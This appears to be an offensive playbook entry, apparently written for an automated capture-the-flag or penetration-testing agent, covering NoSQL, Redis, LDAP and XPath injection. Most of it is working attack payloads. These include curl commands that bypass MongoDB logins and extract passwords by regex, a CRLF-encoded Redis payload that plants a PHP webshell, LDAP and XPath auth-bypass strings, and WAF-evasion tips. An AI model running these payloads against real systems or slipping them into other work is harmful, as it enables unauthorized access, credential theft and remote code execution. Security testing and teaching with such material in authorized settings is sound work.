---
id: web/nosql-ldap-injection
title: NoSQL, LDAP & XPath Injection
domain: web
tags: [nosql, mongodb, redis, ldap, xpath, injection, auth-bypass, operator-injection, regex, json]
triggers: [nosql, mongodb, mongo, $ne, $gt, $where, ldap, xpath, json login, object injection, auth bypass]
summary: Bypass auth and extract data via MongoDB/NoSQL operator injection, Redis command injection, and LDAP/XPath filters.
---
# NoSQL, LDAP & XPath Injection

## 1. NoSQL (MongoDB) Injection
Login/query endpoints that accept JSON objects (or URL-encoded bracket syntax) are prime targets:
```bash
# JSON body: bypass login with operator injection
curl -sk -X POST "$T/login" -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
# target specific user
curl -sk -X POST "$T/login" -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$regex":"^a"}}'
# $gt / $where
-d '{"username":"admin","password":{"$gt":""}}'
-d '{"username":"admin","$where":"sleep(2000) || true"}'
```
- URL-encoded form: `username[$ne]=x&password[$ne]=x`; also `username[$regex]=.*&password[$regex]=.*`.
- If app expects string, try JSON type confusion (`{"username":["admin"],"password":["x"]}`) or `$where` JavaScript.
- Blind extraction with `$regex`: test prefix of password/flag char by char via login success or response time; use `^prefix` regex and check status/body difference.
- `$where` time-based: `{"$where":"function(){return this.password[0]=='a' && sleep(1000)}"}` if JS enabled.
- MongoDB aggregation injection: `$lookup`, `$unionWith`, `$function` (4.4+); check if user input reaches `aggregate` pipeline.
- Dump collections via `$regex` on other fields or via exposed Mongo port 27017 (see `intranet/recon-enum`).

## 2. Redis / Cache Injection
- If a web app builds Redis commands from input (e.g., `SET key user_input`), inject CRLF (`%0d%0a`) to add commands:
```text
value%0d%0aconfig%20set%20dir%20/var/www/html%0d%0aconfig%20set%20dbfilename%20shell.php%0d%0aset%20x%20"<?php system($_GET[c]);?>"%0d%0asave
```
- Check for `redis-cli` access on port 6379; unauth Redis can write SSH keys/cron/webshell via `config set dir/dbfilename` + `save`.
- Redis `EVAL` Lua sandbox escapes are version-dependent; check if `EVAL` accepts user Lua.

## 3. LDAP Injection
- Look for login/search forms backed by LDAP; test username `*`, `admin*`, `*)(uid=*))(|(uid=*`.
- Auth bypass payloads:
```text
username=admin)(|(password=*
username=*)(uid=*))(|(uid=*
password=*
```
- Blind extraction: inject `*` wildcards in filter and observe login/response difference; use `(&(uid=admin)(userPassword=prefix*))` style payloads.
- Check anonymous LDAP bind / directory listing on port 389/636 (see `intranet/recon-enum`).

## 4. XPath Injection
- XML-backed auth/search: username `' or '1'='1`, `admin' or 1=1 or 'a'='a`.
- Blind extraction with `substring`/`count`:
```text
' or substring(//user[1]/password,1,1)='a' or '1'='2
' or count(//user)=1 or 'a'='b
```
- Check response differences/time delays to recover password/flag nodes.

## 5. Detection Tips
- Compare response for `{"$ne":1}` vs `{"$ne":null}`; error messages may reveal Mongo/LDAP driver.
- Look for JSON parsing of nested objects, `req.body.username` passed directly to `findOne`, or string concatenation into LDAP filters.
- If WAF blocks `$` characters, try URL encoding, Unicode escapes (`\u0024ne`), duplicate keys, or alternate operators (`$gt`, `$regex`, `$exists`).

## 6. Escalation & Flag
- Auth bypass -> admin panel/API; enumerate users, password hashes, notes, flags.
- NoSQL data extraction -> dump `flags` collection/table; check `admin` user fields and config docs.
- Record payload and extracted data with `episodes.log` refs in `facts.jsonl`.

## Pitfalls
- JSON key order/duplicate keys can matter; test both raw JSON and form-encoded bracket syntax.
- MongoDB `$where` may be disabled; prefer `$regex`/`$gt` operator injection.
- LDAP payloads need balanced parentheses; error responses help tune.
